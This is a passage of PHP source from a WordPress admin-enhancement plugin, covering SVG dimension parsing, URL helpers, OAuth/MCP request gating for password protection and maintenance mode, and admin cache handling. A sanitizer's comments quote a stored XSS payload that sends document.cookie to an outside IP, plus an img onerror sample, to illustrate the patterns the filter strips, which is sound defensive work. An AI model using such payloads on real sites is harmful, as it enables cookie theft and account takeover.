     * absolute length, return 0/0 so callers can fall back to viewBox.
     *
     * @since 9.2.0
     *
     * @param string $width_raw  Raw `width` attribute value.
     * @param string $height_raw Raw `height` attribute value.
     * @return array{width:int,height:int}
     */
    private function parse_svg_width_height_pair( $width_raw, $height_raw ) {
        $dims = array(
            'width'  => 0,
            'height' => 0,
        );
        $width_raw = (string) $width_raw;
        $height_raw = (string) $height_raw;
        if ( '' === $width_raw || '' === $height_raw ) {
            return $dims;
        }
        // Percentage sizes are not intrinsic dimensions.
        if ( false !== strpos( $width_raw, '%' ) || false !== strpos( $height_raw, '%' ) ) {
            return $dims;
        }
        $width_parsed = $this->parse_svg_absolute_length_value( $width_raw );
        $height_parsed = $this->parse_svg_absolute_length_value( $height_raw );
        if ( empty( $width_parsed['value'] ) || empty( $height_parsed['value'] ) ) {
            return $dims;
        }
        // Require matching units (treat empty as px) to avoid having to convert.
        $width_unit = ( isset( $width_parsed['unit'] ) ? (string) $width_parsed['unit'] : '' );
        $height_unit = ( isset( $height_parsed['unit'] ) ? (string) $height_parsed['unit'] : '' );
        if ( $width_unit !== $height_unit ) {
            return $dims;
        }
        $w = (float) $width_parsed['value'];
        $h = (float) $height_parsed['value'];
        if ( $w <= 0 || $h <= 0 ) {
            return $dims;
        }
        $dims['width'] = (int) round( $w );
        $dims['height'] = (int) round( $h );
        return $dims;
    }

    /**
     * Parse SVG viewBox dimensions.
     *
     * @since 9.2.0
     *
     * @param string $view_box Raw `viewBox` attribute value.
     * @return array{width:int,height:int}
     */
    private function parse_svg_viewbox_dimensions( $view_box ) {
        $dims = array(
            'width'  => 0,
            'height' => 0,
        );
        $view_box = trim( (string) $view_box );
        if ( '' === $view_box ) {
            return $dims;
        }
        $parts = preg_split( '/[\\s,]+/', $view_box );
        if ( !is_array( $parts ) ) {
            return $dims;
        }
        $parts = array_values( array_filter( $parts, 'strlen' ) );
        if ( count( $parts ) < 4 ) {
            return $dims;
        }
        $vb_w = floatval( $parts[2] );
        $vb_h = floatval( $parts[3] );
        if ( $vb_w <= 0 || $vb_h <= 0 ) {
            return $dims;
        }
        $dims['width'] = (int) round( $vb_w );
        $dims['height'] = (int) round( $vb_h );
        return $dims;
    }

    /**
     * Parse an SVG length attribute as an absolute value and unit.
     *
     * Supports unitless values and common absolute units used in SVG. Percentage values
     * are rejected earlier by the caller.
     *
     * @since 9.2.0
     *
     * @param string $raw Raw attribute value.
     * @return array{value:float,unit:string}|array{} Empty array if not parseable.
     */
    private function parse_svg_absolute_length_value( $raw ) {
        $raw = trim( (string) $raw );
        if ( '' === $raw ) {
            return array();
        }
        if ( !preg_match( '/^\\s*([0-9]*\\.?[0-9]+)\\s*(px|pt|pc|mm|cm|in|q)?\\s*$/i', $raw, $matches ) ) {
            return array();
        }
        $value = floatval( $matches[1] );
        if ( $value <= 0 ) {
            return array();
        }
        $unit = ( isset( $matches[2] ) ? strtolower( (string) $matches[2] ) : '' );
        // Normalize empty unit to px (SVG/CSS default).
        if ( '' === $unit ) {
            $unit = 'px';
        }
        return array(
            'value' => $value,
            'unit'  => $unit,
        );
    }

    /**
     * Get an image URL from an ASE setting field, which could be an internal relative URL or an external URL
     * 
     * @since 7.2.1
     */
    public function get_image_url( $ase_settings_field_name ) {
        $options = get_option( ASENHA_SLUG_U, array() );
        if ( isset( $options[$ase_settings_field_name] ) ) {
            if ( false === strpos( $options[$ase_settings_field_name], 'http' ) && false !== strpos( $options[$ase_settings_field_name], '/uploads/' ) ) {
                $logo_image = content_url() . $options[$ase_settings_field_name];
            } else {
                // $maybe_valid_url = filter_var( $options['admin_logo_image'], FILTER_SANITIZE_URL );
                $maybe_valid_url = sanitize_url( $options[$ase_settings_field_name], array('http', 'https') );
                if ( false !== filter_var( $maybe_valid_url, FILTER_VALIDATE_URL ) ) {
                    $logo_image = $maybe_valid_url;
                } else {
                    $logo_image = '';
                }
            }
        } else {
            $logo_image = '';
        }
        return $logo_image;
    }

    /**
     * Get current URL, without query parameters and without trailing slash
     * e.g. https://www.site.com/some-page
     *
     * @return string
     */
    public function get_current_url() {
        $output = '';
        $url = (( is_ssl() ? 'https://' : 'http://' )) . sanitize_text_field( $_SERVER['HTTP_HOST'] ) . sanitize_text_field( $_SERVER['REQUEST_URI'] );
        $url_parts = explode( '?', $url, 2 );
        // limit to max of 2 elements with last element containing the rest of the string
        if ( isset( $url_parts[0] ) ) {
            $output = trim( $url_parts[0], '/' );
        }
        return ( $output ? urldecode( $output ) : '/' );
    }

    /**
     * Get full URL, with query parameters
     * e.g. https://www.site.com/some-page?param=value
     * 
     * @link https://stackoverflow.com/a/6768831
     * @since 7.8.18
     */
    public function get_full_url() {
        $full_url = (( empty( $_SERVER['HTTPS'] ) ? 'http' : 'https' )) . "://{$_SERVER['HTTP_HOST']}{$_SERVER['REQUEST_URI']}";
        return $full_url;
    }

    /**
     * Get array of elements with value of true
     * 
     * @since 7.6.10
     */
    public function get_array_of_keys_with_true_value( $array_with_true_false_values ) {
        $array_of_keys_with_true_value = array();
        if ( is_array( $array_with_true_false_values ) && count( $array_with_true_false_values ) > 0 ) {
            foreach ( $array_with_true_false_values as $key => $value ) {
                if ( $value ) {
                    $array_of_keys_with_true_value[] = $key;
                }
            }
            return $array_of_keys_with_true_value;
        } else {
            return array();
            // default, empty array
        }
    }

    /**
     * Best-effort filter for two known cookie-exfil / img-onerror patterns in
     * user-submitted HTML/JS/CSS. This is not a security boundary — most payloads
     * pass through. Real protection is the unfiltered_html save gate in
     * Settings_Sanitization::sanitize_for_options().
     *
     * @since 7.8.7
     * @param string $code Raw HTML/JS/CSS.
     * @return string Code with matching lines removed.
     */
    public function sanitize_html_js_css_code( $code ) {
        $code_lines = explode( PHP_EOL, $code );
        $sanitized_code_lines = array();
        foreach ( $code_lines as $code_line ) {
            if ( false !== strpos( $code_line, 'src=' ) && false !== strpos( $code_line, 'document.cookie' ) ) {
                // Do nothing. Do not include the code line in the sanitized code.
                // Example of malicious code:
                // 1. Stored XSS vulnerability: <script>new Image().src='http://10.5.7.89:8001/index.php?c='+document.cookie</script>
                // This line of code will send cookies from users browser to a remote server for exploitation
            } else {
                if ( false !== strpos( $code_line, '<img' ) && false !== strpos( $code_line, 'src=' ) && false !== strpos( $code_line, 'onerror' ) ) {
                    // Do nothing. Do not include the code line in the sanitized code.
                    // Example of malicious code:
                    // 1. Stored XSS vulnerability: <img src=x onerror=alert(1)>
                    // This may entail account takeover backdoor
                } else {
                    $sanitized_code_lines[] = $code_line;
                }
            }
        }
        $sanitized_code = implode( PHP_EOL, $sanitized_code_lines );
        return $sanitized_code;
    }

    /**
     * Part of Disable Embeds module
     * Remove all rewrite rules related to embeds.
     * During deactivation / activation.
     *
     * @link https://plugins.trac.wordpress.org/browser/disable-embeds/tags/1.5.0/disable-embeds.php#L86
     * @since 8.0.0
     *
     * @param array $rules WordPress rewrite rules.
     * @return array Rewrite rules without embeds rules.
     */
    public function disable_embeds_rewrites( $rules ) {
        foreach ( $rules as $rule => $rewrite ) {
            if ( false !== strpos( $rewrite, 'embed=true' ) ) {
                unset($rules[$rule]);
            }
        }
        return $rules;
    }

    /**
     * Get an indexed array of public post type slug => label pairs
     * 
     * @since 8.0.1
     */
    public function get_public_post_type_slugs() {
        $asenha_public_post_types = array();
        $public_post_type_names = get_post_types( array(
            'public' => true,
        ), 'names' );
        foreach ( $public_post_type_names as $post_type_name ) {
            $post_type_object = get_post_type_object( $post_type_name );
            $asenha_public_post_types[$post_type_name] = $post_type_object->label;
        }
        asort( $asenha_public_post_types );
        // sort by value, ascending
        return $asenha_public_post_types;
    }

    /**
     * Whether the current request is a Novamira OAuth handshake.
     *
     * Password Protection and Maintenance Mode gate anonymous traffic.
     * Novamira must still be able to discover the authorization server,
     * register a public client, and exchange a device or authorization code.
     * REST routes are matched as a prefix with a slash boundary, so
     * mcp/novamira does not also allow mcp/novamira-oauth, and
     * mcp/novamira-oauth-extra stays gated. A REST request whose route is
     * not a Novamira route is never treated as a discovery request.
     *
     * Well-known discovery documents are matched on exact request paths
     * only. See is_novamira_discovery_request(). Novamira 2.0's front-end
     * authorization URL (/?novamira_oauth=authorize) is matched exactly too.
     * See is_novamira_authorize_request(). Novamira's signed status URLs
     * (confirmations/{id}/wait and the Block Editor Queue finalizer status
     * and events) are matched as exact routes, and its legacy root /token,
     * /register and /authorize fallback is matched too. See
     * is_novamira_legacy_fallback_request().
     *
     * @since 9.1.4
     * @since 9.4.0 Well-known paths are matched exactly, never as a substring.
     * @since 9.5.1 Allows Novamira 2.0's front-end authorization URL.
     *
     * @return bool
     */
    public function is_novamira_auth_request() {
        $rest_route = '';
        if ( isset( $GLOBALS['wp']->query_vars['rest_route'] ) ) {
            $rest_route = (string) $GLOBALS['wp']->query_vars['rest_route'];
        }
        $rest_route = ltrim( $rest_route, '/' );
        $rest_route = rtrim( $rest_route, '/' );
        if ( '' !== $rest_route ) {
            $rest_prefixes = array('novamira/v1/oauth', 'mcp/novamira-oauth', 'mcp/novamira');
            foreach ( $rest_prefixes as $rest_prefix ) {
                if ( $this->path_matches_boundary( $rest_route, $rest_prefix ) ) {
                    return true;
                }
            }
            // Signed status URLs that Novamira hands to the AI client: the approval wait
            // stream and the Block Editor Queue status. Novamira checks the HMAC token
            // itself, and these routes return only a state. Matched exactly.
            if ( 1 === preg_match( '#^novamira/v1/confirmations/[a-f0-9]{32}/wait$#', $rest_route ) ) {
                return true;
            }
            if ( in_array( $rest_route, array('novamira/v1/gutenberg/finalizer-runtime/status', 'novamira/v1/gutenberg/finalizer-runtime/events'), true ) ) {
                return true;
            }
            // Any other REST route stays gated, whatever the request path holds.
            return false;
        }
        return $this->is_novamira_discovery_request() || $this->is_novamira_authorize_request() || $this->is_novamira_legacy_fallback_request();
    }

    /**
     * Whether the current request is one of Novamira's legacy MCP fallback endpoints.
     *
     * MCP clients that skip OAuth discovery call /authorize, /token and
     * /register at the domain root. Novamira 2.0 answers those on
     * template_redirect when WordPress found no page there, and replays
     * /token and /register through the REST server with the route passed
     * directly, so the rest_route query var stays empty. Both the front-end
     * gates and the REST gate must let these through.
     *
     * Matches the exact root paths only (as Novamira does), with the method
     * and parameters each endpoint requires, and only while Novamira is
     * active. A request that sets rest_route is never matched here.
     *
     * @since 9.5.1
     *
     * @return bool
     */
    private function is_novamira_legacy_fallback_request() {
        if ( function_exists( 'wp_doing_ajax' ) && wp_doing_ajax() ) {
            return false;
        }
        if ( defined( 'XMLRPC_REQUEST' ) && XMLRPC_REQUEST ) {
            return false;
        }
        if ( !empty( $GLOBALS['wp']->query_vars['rest_route'] ) ) {
            return false;
        }
        if ( !isset( $_SERVER['REQUEST_URI'] ) ) {
            return false;
        }
        // Compared strictly against fixed paths, never output or stored.
        $request_uri = (string) wp_unslash( $_SERVER['REQUEST_URI'] );
        // phpcs:ignore WordPress.Security.ValidatedSanitizedInput.InputNotSanitized
        $request_path = wp_parse_url( $request_uri, PHP_URL_PATH );
        $request_query = wp_parse_url( $request_uri, PHP_URL_QUERY );
        if ( !is_string( $request_path ) ) {
            return false;
        }
        // phpcs:disable WordPress.Security.NonceVerification
        $has_query = is_string( $request_query ) && '' !== $request_query || !empty( $_GET );
        $method = $this->get_request_method();
        $matched = false;
        if ( '/token' === $request_path && 'POST' === $method ) {
            // OAuth token requests are form-encoded with no query string and always name a grant type.
            $matched = !$has_query && isset( $_POST['grant_type'] ) && is_string( $_POST['grant_type'] ) && !$this->has_wp_public_query_vars( $request_uri );
        } elseif ( '/register' === $request_path && 'POST' === $method ) {
            // Dynamic client registration sends a JSON body with no query string or form parameters.
            $content_type = ( isset( $_SERVER['CONTENT_TYPE'] ) ? strtolower( (string) wp_unslash( $_SERVER['CONTENT_TYPE'] ) ) : '' );
            // phpcs:ignore WordPress.Security.ValidatedSanitizedInput.InputNotSanitized
            $matched = !$has_query && empty( $_POST ) && 0 === strpos( $content_type, 'application/json' );
        } elseif ( '/authorize' === $request_path && 'GET' === $method ) {
            $matched = empty( $_POST ) && isset( $_GET['response_type'], $_GET['client_id'] ) && is_string( $_GET['response_type'] ) && is_string( $_GET['client_id'] ) && !$this->has_wp_public_query_vars( $request_uri );
        }
        // phpcs:enable WordPress.Security.NonceVerification
        if ( !$matched ) {
            return false;
        }
        return $this->is_novamira_plugin_active();
    }

    /**
     * Whether the request contains any WordPress public query variable in $_GET, $_POST, or the URI query string.
     *
     * WordPress core's WP::parse_request() lets $_POST and $_GET override permalink-matched
     * query vars, so attaching public query vars (such as p, page_id, pagename, name, feed,
     * s, or post_type) to an exempted front-end path can resolve arbitrary protected content.
     *
     * @since 9.5.2
     *
     * @param string $request_uri Raw request URI.
     * @return bool
     */
    private function has_wp_public_query_vars( $request_uri = '' ) {
        $public_query_vars = array();
        if ( isset( $GLOBALS['wp'] ) && is_object( $GLOBALS['wp'] ) && isset( $GLOBALS['wp']->public_query_vars ) && is_array( $GLOBALS['wp']->public_query_vars ) ) {
            $public_query_vars = $GLOBALS['wp']->public_query_vars;
        }
        // Core baseline so query-var rejection still holds when $wp->public_query_vars is unavailable.
        $core_query_vars = array(
            'm',
            'p',
            'posts',
            'w',
            'cat',
            'withcomments',
            'withoutcomments',
            's',
            'search',
            'exact',
            'sentence',
            'calendar',
            'page',
            'paged',
            'more',
            'tb',
            'pb',
            'author',
            'order',
            'orderby',
            'year',
            'monthnum',
            'day',
            'hour',
            'minute',
            'second',
            'name',
            'category_name',
            'tag',
            'feed',
            'author_name',
            'pagename',
            'page_id',
            'error',
            'attachment',
            'attachment_id',
            'subpost',
            'subpost_id',
            'preview',
            'robots',
            'favicon',
            'taxonomy',
            'term',
            'cpage',
            'post_type',
            'embed',
            'sitemap',
            'sitemap-subtype',
            'sitemap-stylesheet',
            'rest_route'
        );
        $blocked_keys = array_fill_keys( array_merge( $core_query_vars, $public_query_vars ), true );
        unset($blocked_keys['novamira_oauth']);
        // phpcs:disable WordPress.Security.NonceVerification
        $request_keys = array_merge( ( is_array( $_GET ) ? array_keys( $_GET ) : array() ), ( is_array( $_POST ) ? array_keys( $_POST ) : array() ) );
        // phpcs:enable WordPress.Security.NonceVerification
        if ( is_string( $request_uri ) && '' !== $request_uri ) {
            $query_string = wp_parse_url( $request_uri, PHP_URL_QUERY );
            if ( is_string( $query_string ) && '' !== $query_string ) {
                $uri_params = array();
                parse_str( $query_string, $uri_params );
                if ( is_array( $uri_params ) ) {
                    $request_keys = array_merge( $request_keys, array_keys( $uri_params ) );
                }
            }
        }
        foreach ( $request_keys as $key ) {
            if ( is_string( $key ) && isset( $blocked_keys[$key] ) ) {
                return true;
            }
        }
        return false;
    }

    /**
     * Upper-case HTTP method of the current request, or an empty string.
     *
     * @since 9.5.1
     *
     * @return string
     */
    private function get_request_method() {
        if ( !isset( $_SERVER['REQUEST_METHOD'] ) || !is_string( $_SERVER['REQUEST_METHOD'] ) ) {
            return '';
        }
        return strtoupper( sanitize_key( wp_unslash( $_SERVER['REQUEST_METHOD'] ) ) );
    }

    /**
     * Whether the current request is Novamira 2.0's front-end authorization URL.
     *
     * Novamira 2.0 publishes its authorization endpoint as the home URL with
     * ?novamira_oauth=authorize. A logged-out browser must reach it so
     * Novamira can send the user to log in and approve the connection.
     * Novamira still requires a logged-in user and consent on that screen.
     *
     * Matches only the home URL path and the exact value "authorize", only
     * while Novamira is active, and never for REST, AJAX or XML-RPC requests,
     * so the parameter cannot be added to other URLs to pass the gates.
     *
     * @since 9.5.1
     *
     * @return bool
     */
    private function is_novamira_authorize_request() {
        if ( function_exists( 'wp_doing_ajax' ) && wp_doing_ajax() ) {
            return false;
        }
        if ( defined( 'XMLRPC_REQUEST' ) && XMLRPC_REQUEST ) {
            return false;
        }
        if ( defined( 'REST_REQUEST' ) && REST_REQUEST ) {
            return false;
        }
        if ( !empty( $GLOBALS['wp']->query_vars['rest_route'] ) ) {
            return false;
        }
        // Novamira serves this entry for GET only.
        if ( 'GET' !== $this->get_request_method() ) {
            return false;
        }
        // Compared strictly against a fixed value, never output or stored.
        if ( !isset( $_GET['novamira_oauth'] ) || !is_string( $_GET['novamira_oauth'] ) ) {
            // phpcs:ignore WordPress.Security.NonceVerification.Recommended
            return false;
        }
        // A client that appends its parameters with "?" folds them into the value: authorize?response_type=...
        $entry = (string) wp_unslash( $_GET['novamira_oauth'] );
        // phpcs:ignore WordPress.Security.NonceVerification.Recommended, WordPress.Security.ValidatedSanitizedInput.InputNotSanitized
        if ( 'authorize' !== $entry && 0 !== strpos( $entry, 'authorize?' ) ) {
            return false;
        }
        if ( !isset( $_SERVER['REQUEST_URI'] ) ) {
            return false;
        }
        // sanitize_text_field() would strip %xx octets and change the path.
        $request_uri = (string) wp_unslash( $_SERVER['REQUEST_URI'] );
        // phpcs:ignore WordPress.Security.ValidatedSanitizedInput.InputNotSanitized
        $request_path = wp_parse_url( $request_uri, PHP_URL_PATH );
        if ( !is_string( $request_path ) || '' === $request_path ) {
            return false;
        }
        $home_path = untrailingslashit( (string) wp_parse_url( home_url(), PHP_URL_PATH ) );
        if ( untrailingslashit( $request_path ) !== $home_path ) {
            return false;
        }
        // phpcs:ignore WordPress.Security.NonceVerification.Missing -- Read-only check to reject POST/query-var injection.
        if ( !empty( $_POST ) || $this->has_wp_public_query_vars( $request_uri ) ) {
            return false;
        }
        return $this->is_novamira_plugin_active();
    }

    /**
     * Whether the Novamira plugin is active on this site or network-wide.
     *
     * @since 9.5.1
     *
     * @return bool
     */
    private function is_novamira_plugin_active() {
        $active_plugins = get_option( 'active_plugins', array() );
        if ( is_multisite() ) {
            $sitewide_plugins = get_site_option( 'active_sitewide_plugins', array() );
            if ( is_array( $sitewide_plugins ) ) {
                $active_plugins = array_merge( (array) $active_plugins, array_keys( $sitewide_plugins ) );
            }
        }
        foreach ( (array) $active_plugins as $plugin_basename ) {
            if ( is_string( $plugin_basename ) && 0 === strpos( $plugin_basename, 'novamira/' ) ) {
                return true;
            }
        }
        return false;
    }

    /**
     * Whether the current request is for one of Novamira's OAuth discovery documents.
     *
     * Mirrors the exact paths Novamira itself answers on
     * (Novamira\OAuth\Endpoints\Discovery\discovery_url_paths()):
     * the append forms under the home path, and the RFC 8414 / RFC 9728
     * insert forms at the domain root. One trailing slash is ignored.
     *
     * Requires Novamira to be active, GET or HEAD method only, no query string
     * or GET/POST parameters, and never matches REST, AJAX or XML-RPC requests.
     * Without these guards, an unauthenticated request to a discovery path with
     * POST data or WordPress public query vars (e.g. p, page_id, s, feed) could
     * bypass Password Protection and Maintenance Mode even when Novamira is not
     * installed.
     *
     * @since 9.4.0
     * @since 9.5.2 Require Novamira active, GET/HEAD only, and no query/POST parameters.
     *
     * @return bool
     */
    private function is_novamira_discovery_request() {
        if ( function_exists( 'wp_doing_ajax' ) && wp_doing_ajax() ) {
            return false;
        }
        if ( defined( 'XMLRPC_REQUEST' ) && XMLRPC_REQUEST ) {
            return false;
        }
        if ( defined( 'REST_REQUEST' ) && REST_REQUEST ) {
            return false;
        }
        if ( !empty( $GLOBALS['wp']->query_vars['rest_route'] ) ) {
            return false;
        }
        if ( !in_array( $this->get_request_method(), array('GET', 'HEAD'), true ) ) {
            return false;
        }
        if ( !isset( $_SERVER['REQUEST_URI'] ) ) {
            return false;
        }
        // Compared strictly against a fixed list below, never output or stored.
        // sanitize_text_field() would strip %xx octets and change the path.
        $request_uri = (string) wp_unslash( $_SERVER['REQUEST_URI'] );
        // phpcs:ignore WordPress.Security.ValidatedSanitizedInput.InputNotSanitized
        $request_query = wp_parse_url( $request_uri, PHP_URL_QUERY );
        // OAuth/OIDC well-known discovery documents take no query or body parameters.
        // phpcs:disable WordPress.Security.NonceVerification
        if ( is_string( $request_query ) && '' !== $request_query || false !== strpos( $request_uri, '?' ) || !empty( $_GET ) || !empty( $_POST ) ) {
            return false;
        }
        // phpcs:enable WordPress.Security.NonceVerification
        $request_path = wp_parse_url( $request_uri, PHP_URL_PATH );
        if ( !is_string( $request_path ) || '' === $request_path ) {
            return false;
        }
        $request_path = untrailingslashit( $request_path );
        $home_path = untrailingslashit( (string) wp_parse_url( home_url(), PHP_URL_PATH ) );
        $resource_path = untrailingslashit( (string) wp_parse_url( rest_url( 'mcp/novamira-oauth' ), PHP_URL_PATH ) );
        $protected_resource = '/.well-known/oauth-protected-resource';
        $authorization_server = '/.well-known/oauth-authorization-server';
        $openid_configuration = '/.well-known/openid-configuration';
        $discovery_paths = array(
            $home_path . $protected_resource,
            // RFC 9728 append form.
            $protected_resource . $resource_path,
            // RFC 9728 insert form.
            $home_path . $authorization_server,
            // OAuth append form.
            $authorization_server . $home_path,
            // RFC 8414 insert form.
            $home_path . $openid_configuration,
            // OpenID Connect append form.
            $openid_configuration . $home_path,
        );
        if ( !in_array( $request_path, $discovery_paths, true ) ) {
            return false;
        }
        return $this->is_novamira_plugin_active();
    }

    /**
     * Whether the current request is the MCP Toolkit HTTP endpoint.
     *
     * Password Protection and Maintenance Mode gate anonymous REST.
     * MCP Toolkit lists its tools at mcp/mcp-adapter-default-server.
     * Matching is a prefix with a slash boundary, so a lookalike such as
     * mcp/mcp-adapter-default-server-extra stays gated. The adapter still
     * requires a logged-in user before it returns tools.
     *
     * @since 9.1.4
     *
     * @return bool
     */
    public function is_mcp_toolkit_auth_request() {
        $rest_route = '';
        if ( isset( $GLOBALS['wp']->query_vars['rest_route'] ) ) {
            $rest_route = (string) $GLOBALS['wp']->query_vars['rest_route'];
        }
        $rest_route = ltrim( $rest_route, '/' );
        $rest_route = rtrim( $rest_route, '/' );
        if ( '' === $rest_route ) {
            return false;
        }
        return $this->path_matches_boundary( $rest_route, 'mcp/mcp-adapter-default-server' );
    }

    /**
     * Copy a Basic Authorization header into PHP_AUTH_USER and PHP_AUTH_PW.
     *
     * LiteSpeed and similar hosts often omit HTTP_AUTHORIZATION from $_SERVER
     * until a later request API can see it. Core copies that key in
     * wp_fix_server_vars(), which has already run by the time this plugin
     * loads. Application Passwords then never run, and MCP Toolkit rejects
     * tools/list as an anonymous request.
     *
     * @since 9.1.4
     *
     * @return void
     */
    public function recover_basic_auth_from_request_headers() {
        if ( isset( $_SERVER['PHP_AUTH_USER'] ) || isset( $_SERVER['PHP_AUTH_PW'] ) ) {
            return;
        }
        if ( !isset( $_SERVER['HTTP_AUTHORIZATION'] ) && !isset( $_SERVER['REDIRECT_HTTP_AUTHORIZATION'] ) ) {
            $header = $this->authorization_header_from_request_headers();
            if ( '' !== $header ) {
                $_SERVER['HTTP_AUTHORIZATION'] = $header;
            }
        }
        if ( function_exists( 'wp_populate_basic_auth_from_authorization_header' ) ) {
            wp_populate_basic_auth_from_authorization_header();
        }
    }

    /**
     * Application Password failure from the current request, if auth was attempted.
     *
     * Set while determining the current user. Password Protection and
     * Maintenance Mode must return this error instead of their own gate.
     *
     * @since 9.1.4
     *
     * @return WP_Error|null
     */
    public function get_application_password_authentication_error() {
        global $wp_rest_application_password_status;
        if ( is_wp_error( $wp_rest_application_password_status ) ) {
            return $wp_rest_application_password_status;
        }
        return null;
    }

    /**
     * Authorization header from getallheaders() or apache_request_headers().
     *
     * @since 9.1.4
     *
     * @return string Header value, or an empty string when it is absent.
     */
    private function authorization_header_from_request_headers() {
        $headers = array();
        if ( function_exists( 'getallheaders' ) ) {
            $found = getallheaders();
            if ( is_array( $found ) ) {
                $headers = $found;
            }
        } elseif ( function_exists( 'apache_request_headers' ) ) {
            $found = apache_request_headers();
            if ( is_array( $found ) ) {
                $headers = $found;
            }
        }
        foreach ( $headers as $name => $value ) {
            if ( 'authorization' === strtolower( (string) $name ) && is_string( $value ) ) {
                return $value;
            }
        }
        return '';
    }

    /**
     * Whether the current request is a User Role Manager REST API request.
     *
     * Disable REST API, Password Protection and Maintenance Mode gate REST requests.
     * The User Role Manager admin page talks to asenha-role-manager/v1, so that
     * namespace must pass those gates while the module is enabled. Every route of
     * the namespace still enforces its own capability, nonce and same-origin checks.
     * Matching is a prefix with a slash boundary, so asenha-role-manager/v1-extra stays gated.
     *
     * @since 9.2.0
     *
     * @return bool
     */
    public function is_user_role_manager_rest_request() {
        $options = get_option( ASENHA_SLUG_U, array() );
        if ( !is_array( $options ) || empty( $options['user_role_manager'] ) ) {
            return false;
        }
        $rest_route = '';
        if ( isset( $GLOBALS['wp']->query_vars['rest_route'] ) ) {
            $rest_route = (string) $GLOBALS['wp']->query_vars['rest_route'];
        }
        $rest_route = trim( $rest_route, '/' );
        if ( '' === $rest_route ) {
            return false;
        }
        return $this->path_matches_boundary( $rest_route, 'asenha-role-manager/v1' );
    }

    /**
     * Whether a path equals a prefix or continues with a slash.
     *
     * @since 9.1.4
     *
     * @param string $path   Path or REST route, without a query string.
     * @param string $prefix Allowed prefix, without a trailing slash.
     * @return bool
     */
    private function path_matches_boundary( $path, $prefix ) {
        if ( $path === $prefix ) {
            return true;
        }
        return 0 === strpos( $path, $prefix . '/' );
    }

    /**
     * Mask a sensitive key for settings UI display (asterisks + trailing visible chars).
     *
     * @since 9.0.3
     *
     * @param string $key     Full key value.
     * @param int    $visible Number of trailing characters to leave visible. Default 5.
     * @return string Masked key, or empty string when $key is empty.
     */
    public function asenha_mask_sensitive_key( $key, $visible = 5 ) {
        $key = (string) $key;
        $len = strlen( $key );
        if ( 0 === $len ) {
            return '';
        }
        $visible = \absint( $visible );
        if ( $len <= $visible ) {
            return str_repeat( '*', $len );
        }
        return str_repeat( '*', $len - $visible ) . substr( $key, -$visible );
    }

    /**
     * Keys stored in the non-autoloaded admin cache option.
     *
     * @since 9.2.0
     *
     * @var string[]
     */
    const ADMIN_CACHE_KEYS = array('custom_fields', 'admin_columns_available', 'ab_nodes_workable');

    /**
     * Move admin caches out of the autoloaded extra option on the first wp-admin request.
     *
     * @since 9.2.0
     *
     * @return void
     */
    public static function migrate_admin_cache() {
        $common_methods = new self();
        $common_methods->get_cache();
    }

    /**
     * Option name for admin-only caches. Not autoloaded.
     *
     * @since 9.2.0
     *
     * @return string
     */
    private function get_admin_cache_option_name() {
        return ASENHA_SLUG_U . '_cache';
    }

    /**
     * Get one admin cache key, or the whole cache.
     *
     * @since 9.2.0
     *
     * @param string|null $key Cache key. Null returns the full cache.
     * @return array
     */
    public function get_cache( $key = null ) {
        // Reads never prune or write. Stale post types are dropped on set_cache() and on migration only,
        // so a single request where a post type is not registered cannot wipe its cached entries.
        $cache = $this->get_or_migrate_admin_cache();
        if ( null === $key ) {
            return $cache;
        }
        if ( isset( $cache[$key] ) && is_array( $cache[$key] ) ) {
            return $cache[$key];
        }
        return array();
    }

    /**
     * Store one admin cache key.
     *
     * @since 9.2.0
     *
     * @param string $key   Cache key.
     * @param mixed  $value Cache value.
     * @return bool
     */
    public function set_cache( $key, $value ) {
        $cache = $this->get_or_migrate_admin_cache();
        $cache[$key] = $value;
        if ( is_admin() ) {
            $cache = $this->prune_stale_post_type_caches( $cache );
        }
        return update_option( $this->get_admin_cache_option_name(), $cache, false );
    }

    /**
     * Remove a cache key, or one post-type entry under a cache key.
     *
     * @since 9.2.0
     *
     * @param string      $key    Cache key.
     * @param string|null $subkey Post type key inside custom_fields or admin_columns_available.
     * @return bool
     */
    public function unset_cache( $key, $subkey = null ) {
        $cache = $this->get_or_migrate_admin_cache();
        if ( null === $subkey ) {
            unset($cache[$key]);
        } elseif ( isset( $cache[$key] ) && is_array( $cache[$key] ) ) {
            unset($cache[$key][$subkey]);
        }
        return update_option( $this->get_admin_cache_option_name(), $cache, false );
    }

    /**
     * Read the cache option, or move the legacy keys out of the extra option once.
     *
     * @since 9.2.0
     *
     * @return array
     */
    private function get_or_migrate_admin_cache() {
        $cache = get_option( $this->get_admin_cache_option_name(), null );
        if ( null !== $cache ) {
            return ( is_array( $cache ) ? $cache : array() );
        }
        return $this->migrate_admin_cache_from_extra_option();
    }

    /**
     * Copy admin caches into their own option and remove them from the autoloaded extra option.
     *
     * @since 9.2.0
     *
     * @return array
     */
    private function migrate_admin_cache_from_extra_option() {
        $extra_option_key = ASENHA_SLUG_U . '_extra';
        $options_extra = get_option( $extra_option_key, array() );
        if ( !is_array( $options_extra ) ) {
            $options_extra = array();
        }
        $cache = array();
        $moved = false;
        foreach ( self::ADMIN_CACHE_KEYS as $cache_key ) {
            if ( isset( $options_extra[$cache_key] ) && is_array( $options_extra[$cache_key] ) ) {
                $cache[$cache_key] = $options_extra[$cache_key];
                unset($options_extra[$cache_key]);
                $moved = true;
            }
        }
        if ( is_admin() ) {
            $cache = $this->prune_stale_post_type_caches( $cache );
        }
        update_option( $this->get_admin_cache_option_name(), $cache, false );
        if ( $moved ) {
            update_option( $extra_option_key, $options_extra, true );
        }
        return $cache;
    }

    /**
     * Drop custom-field and available-column caches for post types that are not registered.
     *
     * Admin bar nodes are not a post-type map and are left unchanged.
     *
     * @since 9.2.0
     *
     * @param array $cache Cache array.
     * @return array
     */
    private function prune_stale_post_type_caches( $cache ) {
        if ( !is_array( $cache ) ) {
            return array();
        }
        $post_types = get_post_types();
        if ( empty( $post_types ) || !is_array( $post_types ) ) {
            return $cache;
        }
        foreach ( array('custom_fields', 'admin_columns_available') as $cache_key ) {
            if ( empty( $cache[$cache_key] ) || !is_array( $cache[$cache_key] ) ) {
                continue;
            }
            $cache[$cache_key] = array_intersect_key( $cache[$cache_key], $post_types );
        }
        return $cache;
    }

    /**
     * Whether a widget is the Elementor Pro Login widget rendered on the frontend.
     *
     * Used by Change Login URL and CAPTCHA Protection to add their hidden fields and
     * CAPTCHA to the widget's login form, which posts to wp-login.php but never fires
     * the login_form action. Returns false in the Elementor editor and preview, so
     * nothing is added to the editing canvas.
     *
     * @since 9.3.4
     *
     * @param mixed $widget Widget passed to the elementor/widget/render_content filter.
     * @return bool
     */
    public function is_elementor_frontend_login_widget( $widget ) {
